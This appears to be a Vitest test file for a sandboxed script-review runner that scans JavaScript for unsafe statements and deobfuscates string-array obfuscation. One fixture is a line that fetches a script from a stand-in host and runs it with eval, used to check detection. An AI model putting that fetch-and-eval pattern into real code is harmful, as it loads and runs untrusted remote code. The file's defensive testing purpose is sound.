import { spawnSync } from 'node:child_process';
import { fileURLToPath } from 'node:url';

import { describe, expect, it } from 'vitest';

import { scriptReviewScriptFixture as fixture } from '@daoyuan/script-review/testing/script-fixtures';
import {
  SCRIPT_REVIEW_TOOLS,
  scriptReviewRunnerJobCodec,
  scriptReviewRunnerOutputCodec,
} from '@daoyuan/script-review/workflow/sandbox';

import { runScriptReviewJob } from './runner';

const version = (name: string) => SCRIPT_REVIEW_TOOLS.find((tool) => tool.name === name)!.version;

/** Runs the runner file as the Sandbox image does, with the job bytes on stdin. */
function spawnRunner(stdin: string) {
  const runner = fileURLToPath(new URL('./runner.ts', import.meta.url));
  return spawnSync(process.execPath, ['--max-old-space-size=3072', runner], { input: stdin, encoding: 'utf8' });
}

describe('Script Review Sandbox runner', () => {
  it('reports JS-X-Ray warnings and collected indicators with their spans', async () => {
    const code = "const helper = 'https://cdn.example.top/x.js';\nfetch(helper).then((r) => r.text()).then((c) => eval(c));\n";

    const output = await runScriptReviewJob({ operation: 'scan', code });
    expect(output).toEqual({
      ok: true,
      operation: 'scan',
      version: version('js-x-ray'),
      warnings: [{
        kind: 'unsafe-stmt',
        value: 'eval',
        severity: 'Warning',
        spans: [{ start: { line: 2, column: 48 }, end: { line: 2, column: 55 } }],
      }],
      indicators: [{
        kind: 'url',
        value: 'https://cdn.example.top/x.js',
        spans: [{ start: { line: 1, column: 15 }, end: { line: 1, column: 45 } }],
      }],
    });
  });

  it('reports code the parser cannot read instead of an empty scan', async () => {
    await expect(runScriptReviewJob({ operation: 'scan', code: 'const = 1;' }))
      .resolves.toEqual({ ok: false, reason: 'parse_failed' });
  });

  it('marks webcrack output useful only when its syntax tree differs', async () => {
    // Formatting and quoting alone never yield a derived view.
    await expect(runScriptReviewJob({ operation: 'deobfuscate', code: fixture('clean').content }))
      .resolves.toEqual({ ok: true, operation: 'deobfuscate', version: version('webcrack'), code: null, modules: [] });
    await expect(runScriptReviewJob({ operation: 'deobfuscate', code: "const a = 'x' ;\nf( a )" }))
      .resolves.toMatchObject({ code: null });
    await expect(runScriptReviewJob({ operation: 'deobfuscate', code: 'f(!0, void 0);' }))
      .resolves.toMatchObject({ code: 'f(true, undefined);' });
  });

  it('decodes string-array obfuscation in the isolated evaluator', async () => {
    const output = await runScriptReviewJob({ operation: 'deobfuscate', code: fixture('obfuscated-benign').content });
    expect(output).toEqual({
      ok: true,
      operation: 'deobfuscate',
      version: version('webcrack'),
      code: [
        'const greeting = "Welcome back";',
        'const panel = document.querySelector("#status-panel");',
        'if (panel) {',
        '  panel.textContent = greeting + ", " + getVariables({',
        '    type: "chat"',
        '  }).user_name;',
        '}',
      ].join('\n'),
      modules: [],
    });
  });

  describe('as the Sandbox image runs it', () => {
    it('reads the job Envelope the Worker writes and answers one the Worker reads', () => {
      const job = '{"schemaVersion":1,"data":{"operation":"scan","code":"eval(input);"}}';
      expect(scriptReviewRunnerJobCodec.encodeJson({ operation: 'scan', code: 'eval(input);' })).toBe(job);

      const child = spawnRunner(job);
      expect(child.status).toBe(0);
      expect(scriptReviewRunnerOutputCodec.decodeJson(child.stdout).data).toMatchObject({
        ok: true,
        operation: 'scan',
        warnings: [{ kind: 'unsafe-stmt', value: 'eval' }],
      });
    });

    it('decodes obfuscated code with isolated-vm and exits', () => {
      const child = spawnRunner(scriptReviewRunnerJobCodec.encodeJson({
        operation: 'deobfuscate',
        code: fixture('obfuscated-benign').content,
      }));
      expect(child.status).toBe(0);
      expect(scriptReviewRunnerOutputCodec.decodeJson(child.stdout).data).toMatchObject({
        ok: true,
        operation: 'deobfuscate',
        code: expect.stringContaining('"Welcome back"'),
      });
    });

    it('rejects a job of another protocol version with an answer of its own version', () => {
      const child = spawnRunner('{"schemaVersion":2,"data":{"operation":"scan","code":"eval(input);"}}');
      expect(child.status).toBe(0);
      expect(child.stdout).toBe('{"schemaVersion":1,"data":{"ok":false,"reason":"job_rejected"}}');
    });
  });
});
